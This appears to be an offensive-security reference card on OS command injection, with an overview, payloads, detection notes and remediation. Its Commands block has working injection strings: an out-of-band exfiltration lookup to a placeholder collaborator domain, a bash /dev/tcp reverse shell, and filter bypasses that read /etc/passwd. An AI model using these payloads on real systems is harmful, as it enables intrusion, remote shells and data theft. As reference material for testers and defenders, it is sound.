---
id: WEB-CMDI
title: "OS Command Injection"
category: web-application
attack: ["T1059.004", "T1059.003", "T1190"]
platforms: ["web", "linux", "windows"]
tags: ["command-injection", "rce", "commix", "oob"]
tools: ["commix", "curl", "burpsuite"]
risk: high
---
# OS Command Injection

> **ATT&CK:** T1059.004, T1059.003, T1190 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

OS command injection arises when an application passes unsanitized input into a system shell (ping/traceroute utilities, image/PDF converters, archive handlers, admin tools). The attacker appends shell metacharacters to run arbitrary OS commands as the web process, yielding RCE. In-band results return command output directly; blind variants are confirmed via time delays or out-of-band DNS/HTTP callbacks.

## Commands

```bash
# In-band injection: ; chains an extra command whose output is reflected.
https://<TARGET>/ping?host=127.0.0.1;id
# Time-based blind confirmation when output isn't returned.
127.0.0.1 && sleep 10   (Windows: 127.0.0.1 & ping -n 10 127.0.0.1)
# Automated detection and exploitation of the injectable parameter.
commix -u "https://<TARGET>/ping?host=127.0.0.1" -p host --batch
# Out-of-band exfil: command output is leaked via an attacker-controlled DNS lookup.
127.0.0.1;nslookup `whoami`.<COLLAB_DOMAIN>
# Interactive reverse shell to a listener (nc -lvnp <LPORT>) on Linux targets.
127.0.0.1;bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# Filter-bypass tricks: ${IFS} for blocked spaces and quote insertion to break keyword matching.
cat${IFS}/etc/passwd   |   c\"a\"t /etc/passwd
```

## Detection & OPSEC

Highly detectable. The web process spawns child processes, giving clear EDR process-lineage alerts (Linux auditd/Sysmon-for-Linux execve, Windows Security 4688 / Sysmon 1 showing w3wp/php spawning cmd/sh). Reverse shells open outbound connections visible in NetFlow, proxy, and firewall egress logs; interactive shells often use well-known ports. OOB exfiltration generates attacker-domain DNS queries. Time-based blind injection is slow and low-content but still produces anomalous, consistent response latency. WAFs match shell metacharacters (;, &&, |, backticks, $()).

## Remediation

Do not pass user input to a shell - use native language APIs/libraries for the task (e.g. an ICMP library instead of invoking ping). If an external binary is unavoidable, call it with an argument array (execve-style) so there is no shell to interpret metacharacters, and strictly allowlist/validate each argument. Run the web tier with least privilege, apply strict egress filtering to block reverse shells and OOB callbacks, and alert on web-server processes spawning command interpreters.

## References

- https://owasp.org/www-community/attacks/Command_Injection
- https://attack.mitre.org/techniques/T1059/
- https://github.com/commixproject/commix

